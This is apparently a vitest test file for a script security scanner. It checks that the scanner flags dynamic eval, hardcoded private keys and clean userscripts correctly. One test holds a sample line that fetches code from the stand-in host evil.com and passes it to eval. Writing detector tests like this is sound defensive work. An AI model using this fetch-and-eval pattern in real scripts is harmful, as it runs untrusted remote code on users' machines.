import { describe, it, expect } from 'vitest';
import { validateScriptCode } from '../src/utils/security';

describe('Static Script Security Scanner', () => {
  it('flags dangerous dynamic eval and new Function() calls', () => {
    const maliciousScript = `
      // Some comment
      const payload = await fetch("https://evil.com/code").then(r => r.text());
      eval(payload);
    `;

    const report = validateScriptCode(maliciousScript);
    expect(report.safe).toBe(false);
    expect(report.warnings.some((w) => w.message.includes('eval'))).toBe(true);
  });

  it('flags potential hardcoded private keys', () => {
    const scriptWithSecret = `
      const key = "-----BEGIN PRIVATE KEY-----MIIEvgIBADANBgkqhkiG9w0BAQEFAASC";
    `;

    const report = validateScriptCode(scriptWithSecret);
    expect(report.safe).toBe(false);
    expect(report.warnings.some((w) => w.message.includes('private key'))).toBe(true);
  });

  it('marks clean userscripts as safe with 0 high warnings', () => {
    const cleanScript = `
      (async function() {
        const title = document.querySelector('h1')?.textContent;
        await autobrow.smartFillCV();
        autobrow.toast('Finished form filling!');
      })();
    `;

    const report = validateScriptCode(cleanScript);
    expect(report.safe).toBe(true);
    expect(report.warnings.length).toBe(0);
  });
});
